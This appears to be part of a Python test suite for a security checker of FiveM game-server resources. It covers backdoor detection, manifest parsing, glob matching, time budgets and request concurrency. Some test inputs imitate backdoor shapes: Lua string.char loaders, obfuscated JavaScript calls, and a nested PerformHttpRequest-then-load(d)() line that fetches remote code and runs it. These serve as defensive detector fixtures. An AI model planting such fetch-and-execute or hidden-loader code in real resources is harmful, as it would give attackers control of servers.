            "numbers": lambda: backdoor_scan.lua_hidden_loader("a.lua", "local a = string.char(" + "1," * 400000 + "1)"),
            "names": lambda: backdoor_scan.lua_hidden_loader("a.lua", "local a = string.char(108, 111, 97, 100)\n" * 20000),
            "computed": lambda: backdoor_scan.js_hidden_loader("a.js", "".join(f"this[a('k{i:05d}')](" for i in range(50000))),
            "dots": lambda: backdoor_scan.hidden_manifest_entries("server_scripts {\n" + "'.a/b.js',\n" * 90000 + "}\n"),
        }
        for label, run in megabyte.items():
            started = time.perf_counter()
            found = run()
            self.assertLess(time.perf_counter() - started, self.BOUND, label)
            self.assertLessEqual(len(found), 10, label)
        nested = "PerformHttpRequest(u, function(e, d) " * 40 + "load(d)()" + " end)" * 40
        started = time.perf_counter()
        backdoor_scan.lua_remote_code("a.lua", nested, lua_ast.parse(nested))
        self.assertLess(time.perf_counter() - started, 1.0)

    def test_repeated_lines_are_checked_in_linear_time(self):
        import time
        for name, line in self.LINES:
            files = {"fxmanifest.lua": self.MANIFEST, "c.lua": "", "a.html": "<html></html>", "a.js": ""}
            files[name] = files[name] + (line + "\n") * 20000
            started = time.perf_counter()
            sc.check([{"name": k, "content": v} for k, v in files.items()],
                                 all_names=list(files), resource_name="res")
            took = time.perf_counter() - started
            self.assertLess(took, self.BOUND, f"{name} of {line!r}: {took:.1f} s")

    def test_spaces_after_any_directive_are_read_once(self):
        # Every reader of a one-value directive had the head pattern's two
        # adjacent whitespace runs (see ManifestScanTest): the same file, by
        # every directive a reader looks for.
        import time
        import readme_generator
        import script_validator
        import security_scan
        for directive in ("fx_version", "game", "name", "provide", "files", "client_script", "dependency", "ui_page"):
            manifest = self.MANIFEST + directive + " " * 60000 + "x\n"
            started = time.perf_counter()
            sc.check([{"name": "fxmanifest.lua", "content": manifest}, {"name": "c.lua", "content": ""}],
                     all_names=["fxmanifest.lua", "c.lua"], resource_name="res")
            security_scan.Manifest(manifest)
            readme_generator._DEP_LINE_RE.findall(manifest)
            script_validator._GAME_ANY_RE.search(manifest), script_validator._GAME_GTA5_RE.search(manifest)
            self.assertLess(time.perf_counter() - started, 2.0, directive)
        # and each still reads its value, with or without the call form
        m = security_scan.Manifest("name   (  'shop' )\nprovides 'qb-shop'\n")
        self.assertEqual((m.name, sorted(m.provides)), ("shop", ["qb-shop"]))
        self.assertEqual(readme_generator._DEP_LINE_RE.findall("dependency ( 'ox_lib' )\ndependency'oxmysql'\n"), ["ox_lib", "oxmysql"])
        self.assertEqual(script_validator._GAME_ANY_RE.search("game ( 'rdr3' )").group(1), "rdr3")
        self.assertTrue(script_validator._GAME_GTA5_RE.search("game\t'gta5'"))
        self.assertTrue(sc._FX_VERSION_RE.search("fx_version ( 'cerulean' )"))


class GlobMatchTest(unittest.TestCase):
    """The manifest's patterns are matched as they always were — the rule is
    FXServer's, spelled as a regular expression in sc._glob_regex — by a
    matcher that cannot be made to backtrack: patterns of up to two wildcards
    still run as that expression, longer ones through sc._slow_match."""

    def test_the_linear_matcher_agrees_with_the_expression(self):
        rng = random.Random(20261118)
        pattern_parts = ["a", "b", "/", "*", "**", "**/", "?", ".", "A", "*/", "/**"]
        name_parts = ["a", "b", "/", ".", "A", "ab", "/a"]
        checked = matched = 0
        for _ in range(30000):
            pattern = "".join(rng.choice(pattern_parts) for _ in range(rng.randint(1, 8)))
            name = "".join(rng.choice(name_parts) for _ in range(rng.randint(0, 7)))
            expected = sc._glob_regex(pattern).match(name) is not None
            self.assertEqual(sc._slow_match(sc._glob_tokens(pattern), name), expected, (pattern, name))
            self.assertEqual(sc._glob_matcher(pattern)(name), expected, (pattern, name))
            checked += 1
            matched += expected
        self.assertGreater(matched, checked // 20)      # the sample is not all misses
        self.assertLess(matched, checked - checked // 20)

    def test_what_real_manifests_write(self):
        cases = [("html/**", "html/a/b.js", True), ("html/**", "html", False), ("web/dist/**/*", "web/dist/index.html", True),
                 ("web/build/**/*.*", "web/build/assets/x.css", True), ("web/build/**/*.*", "web/build/noext", False),
                 ("client/*.lua", "client/main.lua", True), ("client/*.lua", "client/sub/main.lua", False),
                 ("locales/??.lua", "locales/en.lua", True), ("HTML/Index.html", "html/index.html", True),
                 ("data/[a].json", "data/[a].json", True), ("stream/**/*.ytd", "stream/cars/a/b.ytd", True)]
        for pattern, name, expected in cases:
            self.assertEqual(sc._matches(pattern, name), expected, (pattern, name))

    def test_a_pattern_of_many_wildcards_takes_no_longer_than_its_length_times_the_names(self):
        started = time.perf_counter()
        self.assertFalse(sc._matches("*a" * 40 + "!", "a" * 280))
        self.assertTrue(sc._matches("**/" + "*a" * 40 + "*", "x/y/" + "a" * 280))
        self.assertLess(time.perf_counter() - started, 1.0)


class LinearReadersTest(unittest.TestCase):
    """The two HTML readers rewritten on 2026-11-18 find what the expressions
    they replace found. Those read a tag that never closes to the end of the
    file, once for every such tag."""

    OLD_TAG = re.compile(r"<(script|link|img)\b[^>]*>", re.IGNORECASE | re.DOTALL)
    OLD_INPUT = re.compile(
        r"<input\b(?![^>]*\btype\s*=\s*['\"]?(?:checkbox|radio|range|button|submit|reset|hidden|color|file|image)\b)"
        r"[^>]*>|<textarea\b|contenteditable\s*=\s*['\"]?(?:true|plaintext-only)|"
        r"createElement\(\s*['\"](?:input|textarea)['\"]\s*\)", re.I)
    PARTS = ["<input", "<INPUT ", " type=", "'hidden'", "\"text\"", "checkbox", " type = \"radio\"", ">", "<", " ", "\n", "x",
             "<textarea", "contenteditable", "=", "true", "'plaintext-only'", "createElement(", "'input'", ")", "<script", "<link",
             "<img", " src='a.js'", " href=\"b.css\"", " rel=stylesheet", "</script>", "types", "<inputs", "type=hiddenx"]

    def samples(self, n=20000):
        rng = random.Random(1811)
        for _ in range(n):
            yield "".join(rng.choice(self.PARTS) for _ in range(rng.randint(0, 14)))

    def test_the_first_text_field(self):
        import security_scan
        hits = 0
        for text in self.samples():
            old = self.OLD_INPUT.search(text)
            self.assertEqual(security_scan.text_input_offset(text), old.start() if old else None, text)
            hits += old is not None
        self.assertGreater(hits, 2000)

    def test_the_tags_a_page_loads_files_with(self):
        hits = 0
        for text in self.samples():
            old = [(m.group(1), m.group(0)) for m in self.OLD_TAG.finditer(text)]
            self.assertEqual(list(sc._html_tags(text)), old, text)
            hits += bool(old)
        self.assertGreater(hits, 2000)


class FindingCapTest(unittest.TestCase):
    def test_under_the_cap_nothing_changes_and_no_note_is_written(self):
        lua = "".join(f"SaveResourceFile('other{i}', 'a', 'b', -1)\n" for i in range(sc.MAX_FINDINGS_PER_RULE))
        result = sc.check(res(server=lua), resource_name="res")
        hits = [f for f in result["findings"] if f["rule"] == "save-resource-file-other-resource"]
        self.assertEqual(len(hits), sc.MAX_FINDINGS_PER_RULE)
        self.assertEqual(result["notes"], [])
        self.assertEqual(result["errors"], sc.MAX_FINDINGS_PER_RULE)

    def test_one_over_the_cap(self):
        lua = "".join(f"SaveResourceFile('other{i}', 'a', 'b', -1)\n" for i in range(sc.MAX_FINDINGS_PER_RULE + 1))
        result = sc.check(res(server=lua), resource_name="res")
        hits = [f for f in result["findings"] if f["rule"] == "save-resource-file-other-resource"]
        self.assertEqual([h["line"] for h in hits], list(range(1, sc.MAX_FINDINGS_PER_RULE + 1)))
        self.assertEqual(result["errors"], sc.MAX_FINDINGS_PER_RULE + 1)
        self.assertEqual(len(result["notes"]), 1)
        self.assertIn("1 more", result["notes"][0])
        self.assertIn(sc.RULES["save-resource-file-other-resource"]["title"], result["notes"][0])

    def test_the_cap_is_above_anything_the_official_resources_have(self):
        # The most any rule reports on the 20 resources the checker was
        # calibrated on is 5 (qbx_police's optional exports).
        self.assertGreaterEqual(sc.MAX_FINDINGS_PER_RULE, 20)
        self.assertGreaterEqual(sc.MAX_MANIFEST_ENTRIES, 1000)
        self.assertGreaterEqual(sc.MAX_PAGE_REFS, 300)


class BudgetTest(unittest.TestCase):
    """check() looks at the clock between its rules and stops when its time is
    up, saying so — whatever a file does to one rule, the rest of the server
    waits no longer than that."""

    FILES = res(client="io.open('a')\n", manifest="fx_version 'cerulean'\ngame 'gtav'\nclient_script 'client.lua'\n")

    def clock(self, step):
        now = [0.0]

        def tick():
            now[0] += step
            return now[0]
        return tick

    def test_with_time_to_spare_every_rule_runs_and_nothing_is_said(self):
        result = sc.check(self.FILES, clock=self.clock(0.0001))
        self.assertEqual(sorted(rules_of(result)), ["lua-restricted-library", "manifest-game-invalid"])
        self.assertEqual(result["notes"], [])
        self.assertEqual(sc.check(self.FILES)["notes"], [])     # the real clock, the real budget

    def test_out_of_time_it_stops_and_says_so(self):
        result = sc.check(self.FILES, budget_seconds=5, clock=self.clock(2.0))
        note = result["notes"][-1]
        self.assertIn("stopped after 5 seconds", note)
        self.assertIn("before", note)
        self.assertLess(len(rules_of(result)), 2)               # a rule that had no time left did not run
        for key in ("framework", "framework_reason", "errors", "warnings", "minor", "findings", "checked", "notes"):
            self.assertIn(key, result)
        self.assertEqual(result["checked"], [f["name"] for f in self.FILES])

    def test_a_rule_already_running_is_never_cut_off_midway(self):
        # Only whole rules are skipped: what is listed is complete for the rules that ran.
        ran = []
        real = sc._rule_syntax

        def syntax(files):
            ran.append("syntax")
            return real(files)
        with mock.patch.object(sc, "_rule_syntax", syntax):
            sc.check(self.FILES, budget_seconds=5, clock=self.clock(2.0))
            sc.check(self.FILES, budget_seconds=5, clock=self.clock(0.01))
        self.assertEqual(ran, ["syntax"])

    def test_the_budget_is_a_few_seconds(self):
        self.assertLessEqual(sc.CHECK_BUDGET_SECONDS, 10)
        self.assertGreaterEqual(sc.CHECK_BUDGET_SECONDS, 3)     # the largest official resource takes about one


class CheckSlotTest(unittest.TestCase):
    """Checks run one at a time, apart from everything else: the thread pool
    they ran on is the one every request's database work uses."""

    FILES = [{"name": "fxmanifest.lua", "content": MANIFEST}]

    def setUp(self):
        engine = create_engine("sqlite://", connect_args={"check_same_thread": False}, poolclass=StaticPool)
        Base.metadata.create_all(engine)
        self.db = sessionmaker(bind=engine)()

    def run_checks(self, n, seconds, wait):
        running = most = 0
        real = sc.check

        def slow(files, **kw):
            nonlocal running, most
            running += 1
            most = max(most, running)
            time.sleep(seconds)
            running -= 1
            return real(files, **kw)

        async def many():
            return await asyncio.gather(*(main._run_check(self.db, "paste", self.FILES) for _ in range(n)),
                                        return_exceptions=True)

        with mock.patch.object(sc, "check", slow), mock.patch.object(main, "CHECKER_WAIT_SECONDS", wait), \
                mock.patch.object(main, "_checker_slots", asyncio.Semaphore(main.CHECKER_SLOTS)):
            return asyncio.run(many()), most

    def test_checks_run_one_at_a_time(self):
        done, most = self.run_checks(4, 0.05, wait=5)
        self.assertEqual([type(d) for d in done], [dict] * 4)
        self.assertLessEqual(main.CHECKER_SLOTS, 2)
        self.assertEqual(most, main.CHECKER_SLOTS)

    def test_a_check_that_waits_too_long_for_its_turn_is_told_the_checker_is_busy(self):
        done, most = self.run_checks(3, 0.4, wait=0.1)
        refused = [d for d in done if not isinstance(d, dict)]
        self.assertEqual(len(refused), 3 - main.CHECKER_SLOTS)
        for e in refused:
            self.assertEqual(e.status_code, 503)
            self.assertEqual(e.detail["error"], "busy")
            self.assertEqual(e.detail["message"], "The checker is busy right now — try again in a minute.")
            self.assertEqual(e.detail["message"].count("."), 1)        # one sentence
            self.assertIn("Retry-After", e.headers)
        self.assertEqual(most, main.CHECKER_SLOTS)
        # Nothing was counted for a check that never ran, and the slot is free again.
        self.assertEqual(checker_stats.snapshot(self.db)["checks"], main.CHECKER_SLOTS)
        again, _ = self.run_checks(1, 0, wait=0.1)
        self.assertIsInstance(again[0], dict)

    def test_the_slot_is_given_back_when_a_check_raises(self):
        async def broken_then_fine():
            with mock.patch.object(sc, "check", side_effect=RuntimeError("boom")):
                try:
                    await main._run_check(self.db, "paste", self.FILES)
                except RuntimeError:
                    pass
            return await main._run_check(self.db, "paste", self.FILES)

        with mock.patch.object(main, "_checker_slots", asyncio.Semaphore(main.CHECKER_SLOTS)), \
                mock.patch.object(main, "CHECKER_WAIT_SECONDS", 0.2):
            self.assertIsInstance(asyncio.run(broken_then_fine()), dict)


class ManifestScanTest(unittest.TestCase):
    """manifest_scan.directives finds what the one-regex readers found."""

    def scan(self, text, names="files?|client_scripts?|ui_page"):
        import manifest_scan
        return [(d.name, d.value, d.line) for d in
                manifest_scan.directives(manifest_scan.head_pattern(names), text)]

    def test_blocks_strings_and_the_call_form(self):
        text = "\n\nfiles {\n  'a.html',\n  'b.js'\n}\n\tclient_script 'c.lua'\nui_page('a.html')\nfiles({ 'x' })\n"
        self.assertEqual(self.scan(text), [
            ("files", "{\n  'a.html',\n  'b.js'\n}", 3),
            ("client_script", "'c.lua'", 7),
            ("ui_page", "'a.html'", 8),
            ("files", "{ 'x' }", 9),
        ])

    def test_a_directive_inside_a_block_is_part_of_it(self):
        self.assertEqual(self.scan("files {\nui_page 'x'\n}\nui_page 'y'\n"),
                         [("files", "{\nui_page 'x'\n}", 1), ("ui_page", "'y'", 4)])

    def test_an_unclosed_block_is_skipped_and_later_strings_still_found(self):
        self.assertEqual(self.scan("ui_page 'a'\nfiles {\nfiles {\nui_page 'b'\n"),
                         [("ui_page", "'a'", 1), ("ui_page", "'b'", 4)])

    def test_not_mid_line_and_not_without_a_value(self):
        self.assertEqual(self.scan("local files = {}\nx = 1 files {'a'}\nfiles\n"), [])

    def test_spaces_after_a_directive_are_read_once(self):
        # `\\s*\\(?\\s*` let a run of spaces be split between its two halves in
        # every way before giving up: 16,000 spaces after `files` took 1.2 s and
        # four times that for twice as many, on every manifest reader. The
        # checker takes a megabyte without an account. Found 2026-11-10.
        import time
        for value, expected in (("x", []), ("{ 'a' }", [("files", "{ 'a' }", 1)]), ("( 'a' )", [("files", "'a'", 1)])):
            text = "files" + " " * 60000 + value + "\n"
            started = time.perf_counter()
            self.assertEqual(self.scan(text), expected)
            self.assertLess(time.perf_counter() - started, 1.0, value)
        self.assertEqual(self.scan("files\n\n(\n\n'a')\n"), [("files", "'a'", 1)])


if __name__ == "__main__":
    unittest.main(verbosity=1)
